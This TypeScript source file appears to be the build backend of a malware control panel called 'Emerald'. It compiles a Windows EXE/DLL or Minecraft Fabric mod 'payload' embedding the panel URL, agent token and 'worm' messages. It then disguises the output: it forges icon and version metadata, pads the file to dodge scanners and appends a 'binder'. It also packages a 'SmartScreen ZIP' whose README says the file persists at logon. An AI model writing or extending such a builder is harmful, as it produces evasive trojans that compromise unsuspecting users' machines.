import { spawn } from "node:child_process";
import { createWriteStream, existsSync, readdirSync } from "node:fs";
import { copyFile, mkdir, readFile, readdir, rm, stat, writeFile } from "node:fs/promises";
import path from "node:path";
import { db } from "@/lib/db";
import { putObject, getObjectBuffer } from "@/lib/storage";

const STORAGE = path.resolve(process.env.UPLOAD_DIR || ".storage");
const ROOT = process.cwd();

function resolveTool(envName: string, localCandidates: string[], fallback: string) {
  const configured = process.env[envName];
  if (configured && configured !== fallback) return configured;
  for (const candidate of localCandidates) {
    if (existsSync(candidate)) return candidate;
  }
  return fallback;
}

function findJdk() {
  const base = path.join(ROOT, ".tools", "jdk");
  if (existsSync(base)) {
    for (const dir of readdirSync(base)) {
      const bin = path.join(base, dir, "bin");
      if (existsSync(path.join(bin, "javac.exe"))) return bin;
    }
  }
  const javaHome = process.env.JAVA_HOME;
  if (javaHome && existsSync(path.join(javaHome, "bin", "javac.exe"))) {
    return path.join(javaHome, "bin");
  }
  return "";
}

function findGcc() {
  if (process.env.CC && existsSync(process.env.CC)) return process.env.CC;
  const base = path.join(process.env.LOCALAPPDATA || "", "Microsoft", "WinGet", "Packages");
  if (existsSync(base)) {
    try {
      for (const dir of readdirSync(base)) {
        if (!dir.toLowerCase().includes("winlibs")) continue;
        const candidate = path.join(base, dir, "mingw64", "bin", "gcc.exe");
        if (existsSync(candidate)) return candidate;
      }
    } catch {
      // no access
    }
  }
  return "";
}

async function setProgress(id: string, progress: number, stage: string) {
  await db.build.update({ where: { id }, data: { status: "BUILDING", progress, stage } });
}

function run(
  command: string,
  args: string[],
  opts: { cwd?: string; env?: Record<string, string | undefined> } = {},
) {
  return new Promise<{ code: number; stdout: string; stderr: string }>((resolve) => {
    const child = spawn(command, args, {
      cwd: opts.cwd,
      env: { ...process.env, ...opts.env },
      windowsHide: true,
    });
    let stdout = "";
    let stderr = "";
    child.stdout.on("data", (d) => {
      stdout += d.toString();
      if (stdout.length > 200_000) stdout = stdout.slice(-200_000);
    });
    child.stderr.on("data", (d) => {
      stderr += d.toString();
      if (stderr.length > 200_000) stderr = stderr.slice(-200_000);
    });
    child.on("error", (err) => resolve({ code: -1, stdout, stderr: stderr + err.message }));
    child.on("close", (code) => resolve({ code: code ?? -1, stdout, stderr }));
  });
}

function parseVersion(value: string | undefined, fallback: number[]) {
  if (!value) return fallback;
  const parts = value.split(".").map((n) => Number.parseInt(n, 10) || 0);
  while (parts.length < 4) parts.push(0);
  return parts.slice(0, 4);
}

async function applyPeResources(
  file: string,
  iconPath: string | null,
  meta: Record<string, string>,
) {
  const pe = (await import("pe-library")) as typeof import("pe-library");
  const ResEdit = await import("resedit");
  const buffer = await readFile(file);
  const exe = pe.NtExecutable.from(buffer);
  const res = pe.NtExecutableResource.from(exe);

  if (iconPath) {
    const iconFile = ResEdit.Data.IconFile.from(await readFile(iconPath));
    ResEdit.Resource.IconGroupEntry.replaceIconsForResource(
      res.entries,
      1,
      1033,
      iconFile.icons.map((i) => i.data),
    );
  }

  const strings: Record<string, string> = {};
  if (meta.fileDescription) strings.FileDescription = meta.fileDescription;
  if (meta.companyName) strings.CompanyName = meta.companyName;
  if (meta.productName) strings.ProductName = meta.productName;
  if (meta.copyright) strings.LegalCopyright = meta.copyright;
  if (meta.originalFilename) strings.OriginalFilename = meta.originalFilename;
  strings.InternalName = (meta.originalFilename || path.basename(file)).replace(/^payload\.bin\./, "").replace(/\.[^.]+$/, "");
  strings.FileVersion = meta.fileVersion || "1.0.0.0";
  strings.ProductVersion = meta.productVersion || meta.fileVersion || "1.0.0.0";

  let list = ResEdit.Resource.VersionInfo.fromEntries(res.entries);
  let vi = list[0];
  if (!vi) {
    vi = ResEdit.Resource.VersionInfo.create({
      lang: 1033,
      fixedInfo: {
        fileOS: 0x40004,
        fileType: 1,
        fileSubtype: 0,
      },
      strings: [{ lang: 1033, codepage: 1200, values: strings }],
    });
    list = [vi];
  } else {
    const fv = parseVersion(meta.fileVersion, [1, 0, 0, 0]);
    const pv = parseVersion(meta.productVersion || meta.fileVersion, fv);
    vi.setFileVersion(fv[0], fv[1], fv[2], fv[3], 1033);
    vi.setProductVersion(pv[0], pv[1], pv[2], pv[3], 1033);
    vi.setStringValues({ lang: 1033, codepage: 1200 }, strings, true);
  }
  vi.outputToResourceEntries(res.entries);
  res.outputResource(exe);
  const output = Buffer.from(exe.generate());
  await writeFile(file, output);
}

async function appendPadding(file: string, megabytes: number) {
  if (megabytes <= 0) return;
  const stream = createWriteStream(file, { flags: "a" });
  const chunk = Buffer.alloc(8 * 1024 * 1024, 0);
  let remaining = megabytes * 1024 * 1024;
  while (remaining > 0) {
    const size = Math.min(remaining, chunk.length);
    if (!stream.write(size === chunk.length ? chunk : chunk.subarray(0, size))) {
      await new Promise((resolve) => stream.once("drain", resolve));
    }
    remaining -= size;
  }
  await new Promise<void>((resolve) => stream.end(resolve));
}

export async function runBuild(buildId: string) {
  const started = Date.now();
  const build = await db.build.findUnique({
    where: { id: buildId },
    include: { owner: true },
  });
  if (!build) return;
  const tmp = path.join(STORAGE, "tmp", `build-${build.id}`);
  let sourceFile = "";
  let fileKey = "";
  try {
    await mkdir(tmp, { recursive: true });
    await setProgress(build.id, 4, "Preparing configuration");

    const [flags, worm] = await Promise.all([
      db.featureFlag.findMany({ where: { ownerId: build.ownerId } }),
      db.wormMessage.findMany({ where: { ownerId: build.ownerId }, orderBy: { position: "asc" } }),
    ]);
    const config = {
      panelUrl: process.env.APP_URL || "http://localhost:3000",
      token: build.owner.agentToken,
      buildId: build.id,
      version: process.env.LATEST_STUB_VERSION || "1.5.7",
      modules: Object.fromEntries(
        flags.map((f) => [f.key, { enabled: f.enabled, config: f.config ?? {} }]),
      ),
      worm: worm.map((w) => w.text),
    };

    const javaBin = findJdk();
    const java = javaBin ? path.join(javaBin, "javac.exe") : resolveTool("JAVAC_BIN", [], "javac");
    const jarTool = javaBin ? path.join(javaBin, "jar.exe") : resolveTool("JAR_BIN", [], "jar");
    const go = resolveTool("GO_BIN", [path.join(ROOT, ".tools", "go", "bin", "go.exe")], "go");

    if (build.format === "EXE" || build.format === "DLL") {
      const isDll = build.format === "DLL";
      const configB64 = Buffer.from(JSON.stringify(config)).toString("base64");
      const out = path.join(tmp, isDll ? "payload.bin.dll" : "payload.bin.exe");
      const ldflags = [
        "-s",
        "-w",
        `-X main.panelURL=${config.panelUrl}`,
        `-X main.agentToken=${config.token}`,
        `-X main.buildID=${config.buildId}`,
        `-X main.configB64=${configB64}`,
        `-X main.buildMode=${isDll ? "dll" : "exe"}`,
        `-X main.version=${config.version}`,
      ].join(" ");
      const args = [
        "build",
        "-mod=vendor",
        "-trimpath",
        "-ldflags",
        ldflags,
        "-o",
        out,
      ];
      if (isDll) args.push("-buildmode=c-shared", "-tags", "dll");
      args.push(".");

      await setProgress(build.id, 12, "Compiling Windows payload");
      const cc = findGcc() || "x86_64-w64-mingw32-gcc";
      const env: Record<string, string> = {
        GOOS: "windows",
        GOARCH: "amd64",
        CGO_ENABLED: isDll ? "1" : "0",
        CC: cc,
      };
      if (isDll && cc.includes(path.sep)) {
        env.PATH = `${path.dirname(cc)}${path.delimiter}${process.env.PATH ?? ""}`;
      }
      const result = await run(go, args, {
        cwd: path.join(ROOT, "stub", "windows"),
        env,
      });
      if (result.code !== 0) {
        throw new Error(
          result.stderr.trim().slice(0, 900) ||
            "Go compiler failed. Is the Go toolchain installed?",
        );
      }
      sourceFile = out;
    } else {
      await setProgress(build.id, 10, "Compiling Fabric payload");
      const classes = path.join(tmp, "classes");
      await mkdir(classes, { recursive: true });
      const sourcesDir = path.join(ROOT, "stub", "fabric", "src", "emerald");
      const { readdir } = await import("node:fs/promises");
      const sources = (await readdir(sourcesDir))
        .filter((n) => n.endsWith(".java"))
        .map((n) => path.join(sourcesDir, n));
      const loader = path.join(ROOT, "stub", "fabric", "lib", "fabric-loader.jar");
      const compile = await run(
        java,
        ["-encoding", "UTF-8", "-cp", loader, "-d", classes, ...sources],
        { env: { JAVA_HOME: javaBin ? path.dirname(javaBin) : process.env.JAVA_HOME } },
      );
      if (compile.code !== 0) throw new Error(compile.stderr.slice(0, 900) || "javac failed");

      await mkdir(path.join(classes, "config"), { recursive: true });
      await writeFile(path.join(classes, "emerald-config.json"), JSON.stringify(config));

      const manifestPath = path.join(tmp, "MANIFEST.MF");
      await writeFile(manifestPath, "Manifest-Version: 1.0\r\nMain-Class: emerald.EmeraldAgent\r\n\r\n");
      if (build.format === "MOD") {
        await copyFile(path.join(ROOT, "stub", "fabric", "fabric.mod.json"), path.join(classes, "fabric.mod.json"));
        const modPath = path.join(classes, "fabric.mod.json");
        const mod = JSON.parse(await readFile(modPath, "utf8")) as Record<string, unknown>;
        mod.version = config.version;
        await writeFile(modPath, JSON.stringify(mod, null, 2));
      }
      const out = path.join(tmp, "payload.bin.jar");
      await setProgress(build.id, 24, "Packaging JAR");
      const packageResult = await run(jarTool, [
        "--create",
        "--file",
        out,
        "--manifest",
        manifestPath,
        "-C",
        classes,
        ".",
      ]);
      if (packageResult.code !== 0) throw new Error(packageResult.stderr.slice(0, 900) || "jar failed");
      sourceFile = out;
    }

    await setProgress(build.id, 40, "Applying icon and version resources");
    if (build.format === "EXE" || build.format === "DLL") {
      let iconPath: string | null = null;
      if (build.iconKey) {
        iconPath = path.join(tmp, "icon.ico");
        await writeFile(iconPath, await getObjectBuffer(build.iconKey));
      } else {
        const fallback = path.join(ROOT, "assets", "icon.ico");
        iconPath = fallback;
      }
      const meta = (build.versionMeta ?? {}) as Record<string, string>;
      await applyPeResources(sourceFile, iconPath, meta).catch(async (err) => {
        await db.build.update({
          where: { id: build.id },
          data: { stage: `Resource edit warning: ${String(err).slice(0, 120)}` },
        });
      });
    }

    if (build.pumpSize > 0) {
      await setProgress(build.id, 55, `Padding ${build.pumpSize} MB`);
      await appendPadding(sourceFile, build.pumpSize);
    }
    if (build.binder) {
      await setProgress(build.id, 70, "Appending binder");
      const binder = await getObjectBuffer(build.binder);
      const stream = createWriteStream(sourceFile, { flags: "a" });
      await new Promise<void>((resolve, reject) => {
        stream.write(binder, (err) => (err ? reject(err) : resolve()));
        stream.end();
      });
    }

    await setProgress(build.id, 82, "Moving to storage");
    fileKey = `builds/${build.ownerId}/${build.id}/${build.filename}`;
    const finalBuffer = await readFile(sourceFile);
    await putObject(fileKey, finalBuffer, "application/octet-stream");

    let zipKey: string | null = null;
    if (build.advancedZip) {
      await setProgress(build.id, 90, "Creating SmartScreen ZIP");
      const JSZip = (await import("jszip")).default;
      const zip = new JSZip();
      zip.file(build.filename, finalBuffer);
      const meta = (build.versionMeta ?? {}) as Record<string, string>;
      zip.file(
        "README.txt",
        [
          "Emerald payload package",
          `File: ${build.filename}`,
          `Format: ${build.format}`,
          `Version: ${process.env.LATEST_STUB_VERSION || "1.5.7"}`,
          meta.fileDescription ? `Description: ${meta.fileDescription}` : "",
          meta.fileVersion ? `File version: ${meta.fileVersion}` : "",
          "",
          "Run the executable to install the session. It starts on logon after the first run.",
        ].join("\r\n"),
      );
      const zipBuffer = await zip.generateAsync({ type: "nodebuffer", compression: "DEFLATE" });
      zipKey = `builds/${build.ownerId}/${build.id}/${build.filename.replace(/\.\w+$/, "")}.zip`;
      await putObject(zipKey, zipBuffer, "application/zip");
    }

    const info = await stat(sourceFile);
    await db.build.update({
      where: { id: build.id },
      data: {
        status: "READY",
        progress: 100,
        stage: "Ready",
        fileKey,
        zipKey,
        fileUrl: `/api/builds/${build.id}/download`,
        fileSize: info.size,
        completedAt: new Date(),
        error: null,
      },
    });
    await db.auditLog.create({
      data: {
        ownerId: build.ownerId,
        action: "build.ready",
        meta: { buildId: build.id, bytes: info.size, ms: Date.now() - started },
      },
    });
  } catch (err) {
    await db.build.update({
      where: { id: build.id },
      data: {
        status: "FAILED",
        stage: "Failed",
        error: (err as Error).message.slice(0, 1200),
      },
    });
  } finally {
    if (fileKey) {
      // source temp removed; storage copy remains
    }
    await rm(tmp, { recursive: true, force: true }).catch(() => {});
  }
}



